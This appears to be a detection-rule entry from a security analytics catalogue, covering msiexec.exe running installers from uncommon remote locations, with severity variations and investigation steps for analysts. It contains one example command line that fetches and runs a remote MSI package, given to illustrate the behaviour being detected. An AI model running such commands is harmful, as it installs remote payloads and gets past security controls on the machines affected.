# Msiexec execution of an executable from an uncommon remote location
Sev: Informational
Tactic: Stealth (TA0005)
Tech: System Binary Proxy Execution: Msiexec (T1218.007)
ReqData: XDR Agent
Tags: LOLBIN Execution Analytics
ActP: 14 Days
TestP: N/A (single event)
DedupP: 7 Days
src: analytics-alerts/alerts-by-name/msiexec-execution-of-an-executable-from-an-uncommon-remote-location

## Description

Msiexec is the command-line utility for the Windows Installer. Adversaries may abuse msiexec.exe to proxy execution of malicious payloads from remote locations.

## Attacker's goals

Evading security controls and executing arbitrary files from the web.

## Investigative actions

Monitor the command-line arguments of msiexec.exe, For example, the command line - msiexec /i http://some_domain.com/www/executable.msi can be legitimate or malicious. Validate the following criteria, if none of them are correct, follow incident response procedures: Check execution of msiexec and the IP/Domain that used. Is the URL that is encoded in the command line trusted. Is executed DLL or MSI file known as legitimate. Is the initiating process legitimate and the user running it knows of its use.

## Variations (fields that differ from the rule above)

### Msiexec execution of an executable from an uncommon remote location by an RMM tool
Sev: High

**Description:**
Msiexec is the command-line utility for the Windows Installer. Adversaries may abuse msiexec.exe to proxy execution of malicious payloads from remote locations. This process was executed by a Remote Monitoring & Management tool.

### Msiexec execution of an executable from an uncommon remote location with a specific port
Sev: High

### Msiexec execution of an executable from an uncommon remote location without properties
Sev: Medium

**Description:**
Msiexec is the command-line utility for the Windows Installer. Adversaries may abuse msiexec.exe to proxy execution of malicious payloads from remote locations. Execution without properties is more common in malware.
